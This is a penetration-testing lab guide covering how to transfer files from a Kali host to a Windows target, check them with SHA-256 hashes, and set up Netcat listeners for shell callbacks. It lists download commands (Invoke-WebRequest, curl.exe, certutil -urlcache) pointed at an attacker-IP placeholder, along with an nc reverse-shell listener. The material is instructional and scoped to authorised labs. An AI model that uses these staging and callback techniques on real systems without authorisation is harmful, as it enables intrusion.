# Windows File Transfer and Shells

## Objective

Transfer authorised assessment tools or files between Kali and Windows, verify integrity, and understand the difference between a listening service, a successful transfer and an interactive shell.

> **Command format:** Replace values written as `__LIKE_THIS__` with the matching target or lab value. See the [Command and Placeholder Style Guide](../COMMAND-STYLE.md) for placeholder names, comments and command breakdowns.

## 1. Before transferring

Confirm:
- The target can reach the attack host over the VPN.
- The correct VPN interface and address are selected.
- The required port is reachable.
- The destination directory is writable by the process identity.
- The file is appropriate for the target architecture and OS.
- The transfer method is permitted by the lab scope.

Use ip -br addr or ip route get TARGET on Kali to identify the interface/address used to reach the target.

## 2. Serve a file from Kali

From the directory containing the file:

~~~bash
# Start a simple HTTP server for file downloads.
python3 -m http.server 8000 --bind 0.0.0.0
~~~

**Command breakdown**

| Part | Type | Meaning |
|---|---|---|
| `python3` | Command/tool | Starts Python 3. |
| `-m` | Flag | Runs a Python module as a script. |
| `http.server` | Module | Starts Python's basic HTTP file server. |
| `8000` | Argument/value | TCP port where the HTTP server listens. Change it if this port is already in use. |
| `--bind` | Flag | Sets the local address/interface where the server listens. |
| `0.0.0.0` | Argument/value | Listens on all IPv4 interfaces. Use this only when the target needs to reach the server over the lab/VPN network. |


This serves files for download; the standard Python HTTP server does not provide an upload endpoint. Because `0.0.0.0` listens on all IPv4 interfaces, stop the server when the transfer is complete and do not expose it on an untrusted network.

Verify the local server first:

~~~bash
# Send an HTTP request or download the requested file.
curl -I http://127.0.0.1:8000/__FILE_NAME__
~~~

**Command breakdown**

| Part | Type | Meaning |
|---|---|---|
| `curl` | Command/tool | Transfers data using a URL, including HTTP/HTTPS requests. |
| `__FILE_NAME__` | Placeholder | Name of the file. |
| `-I` | Flag/option | curl: sends a HEAD request and retrieves headers only, not the response body. |


A HEAD response tests headers only. It does not download the body. Watch the server log for a request from the target.

## 3. Download from Windows

PowerShell:

~~~powershell
# Download the requested file over HTTP/HTTPS.
Invoke-WebRequest -Uri 'http://__ATTACKER_IP__:8000/__FILE_NAME__' -OutFile 'C:\Windows\Temp\__FILE_NAME__'
~~~

**Command breakdown**

| Part | Type | Meaning |
|---|---|---|
| `Invoke-WebRequest` | Command/tool | PowerShell cmdlet that sends an HTTP/HTTPS request. |
| `__ATTACKER_IP__` | Placeholder | Kali/VPN IP address reachable from the target. |
| `__FILE_NAME__` | Placeholder | Name of the file. |
| `-Uri` | Flag/option | Invoke-WebRequest: sets the URL to request. |
| `-OutFile` | Flag/option | Invoke-WebRequest: saves the response body to the specified file. |


Windows curl:

~~~cmd
REM Send an HTTP request or download the requested file.
curl.exe --fail --show-error --location --output C:\Windows\Temp\__FILE_NAME__ http://__ATTACKER_IP__:8000/__FILE_NAME__
~~~

**Command breakdown**

| Part | Type | Meaning |
|---|---|---|
| `curl.exe` | Command/tool | Windows curl client for transferring data using a URL. |
| `__FILE_NAME__` | Placeholder | Name of the file. |
| `__ATTACKER_IP__` | Placeholder | Kali/VPN IP address reachable from the target. |
| `--fail` | Flag/option | curl: returns an error for HTTP error status codes. |
| `--show-error` | Flag/option | curl: displays an error message when a request fails. |
| `--location` | Flag/option | curl: follows HTTP redirects. |
| `--output` | Flag/option | curl: saves the response body to the specified file. |


Certutil:

~~~cmd
REM Use certutil to download a file or calculate its hash.
certutil.exe -urlcache -split -f http://__ATTACKER_IP__:8000/__FILE_NAME__ C:\Windows\Temp\__FILE_NAME__
~~~

**Command breakdown**

| Part | Type | Meaning |
|---|---|---|
| `certutil.exe` | Command/tool | Windows certificate utility that also has URL-cache and file-hashing functions. |
| `-urlcache` | Command option | Selects certutil's URL-cache operation. With a URL, it can fetch the resource into the local URL cache. |
| `__ATTACKER_IP__` | Placeholder | Kali/VPN IP address reachable from the target. |
| `__FILE_NAME__` | Placeholder | Name of the file. |
| `-split` | Option | An additional certutil option supported by the URL-cache operation. Check `certutil -URLcache -?` on the target version for its exact behaviour. |
| `-f` | Option | Forces certutil to fetch the specified URL and update the cache. |


Certutil syntax and availability vary by Windows version and policy. Check `certutil -URLcache -?` on the target version before relying on the options. Do not interpret a generic completion message as proof that the intended file exists.

## 4. Verify the transfer

On Windows:

~~~cmd
REM Check whether the downloaded file exists at the expected path.
dir C:\Windows\Temp\__FILE_NAME__
REM Use certutil to download a file or calculate its hash.
certutil.exe -hashfile C:\Windows\Temp\__FILE_NAME__ SHA256
~~~

**Command breakdown**

| Part | Type | Meaning |
|---|---|---|
| `dir` | Command/tool | Lists files and directories. |
| `__FILE_NAME__` | Placeholder | Name of the file. |
| `certutil.exe` | Command/tool | Windows certificate utility that also has a file-hashing function. |
| `-hashfile` | Command option | Calculates a cryptographic hash of the file that follows. |
| `SHA256` | Argument/value | Selects SHA-256 as the hashing algorithm. |


On Kali:

~~~bash
# Calculate the file's SHA-256 hash.
sha256sum __FILE_NAME__
~~~

**Command breakdown**

| Part | Type | Meaning |
|---|---|---|
| `sha256sum` | Command/tool | Calculates a SHA-256 hash so file integrity can be checked. |
| `__FILE_NAME__` | Placeholder | Name of the file. |


Compare hashes. An HTTP 200 response confirms that the server returned a successful response, not that the client saved the complete file to the intended path.

If a file is missing:
- Inspect the actual command and quoting.
- Check the HTTP method in the server log (GET retrieves a body; HEAD retrieves headers).
- Check the destination path and write permissions.
- Check the command's exit code and error output.
- Check whether endpoint protection or application control blocked/quarantined the file.
- Re-check the file immediately after transfer.

Do not assume Defender caused deletion without checking its event history.

## 5. Alternative transfer paths

Depending on the target and permitted network path:
- SMB share from the attack host or another accessible server.
- Existing FTP service.
- PowerShell web requests.
- Built-in certutil URL retrieval.
- Base64 text transfer for small files only.

Base64 is inefficient for large binaries and can be corrupted by terminal wrapping or quoting. Verify decoded file size and hash.

## 6. Shell and listener basics

A listener being open does not prove a payload executed or a callback succeeded.

For a lab callback:
1. Confirm the target can route to the chosen VPN address.
2. Confirm the listener is bound to the intended interface.
3. Confirm the target process can execute the client-side component.
4. Confirm endpoint protection or application control has not blocked it.
5. Check network logs and target process/output.
6. Verify the identity with whoami after a session arrives.

On Kali, a common Netcat listener format is:

~~~bash
# Start a Netcat listener on the selected port.
nc -lvnp 4444
~~~

**Command breakdown**

| Part | Type | Meaning |
|---|---|---|
| `nc` | Command/tool | Netcat. Opens network connections or listens for incoming connections. |
| `-l` | Flag | Listens for incoming connections instead of starting an outbound connection. |
| `-v` | Flag | Displays more connection details. |
| `-n` | Flag | Skips DNS lookups and uses numeric addresses. |
| `-p` | Flag | Sets the local port to listen on. |
| `4444` | Argument/value | TCP port where Netcat waits for a connection. |


The target callback address must be the attack-host VPN address reachable from the target, not necessarily the Wi-Fi/LAN address or 127.0.0.1.

## 7. Shell quality and limitations

A shell may be:
- A one-shot command execution result.
- A non-interactive command channel.
- A basic reverse shell.
- A fully interactive remote session.

Do not assume that an interactive prompt means a stable TTY or that Ctrl-C is safe. Understand whether the client process, listener or target process will be interrupted.

## References

- [Python http.server](https://docs.python.org/3/library/http.server.html)
- [Microsoft - curl command](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/curl)
- [Microsoft - certutil](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/certutil)
- [Microsoft - Invoke-WebRequest](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.utility/invoke-webrequest)
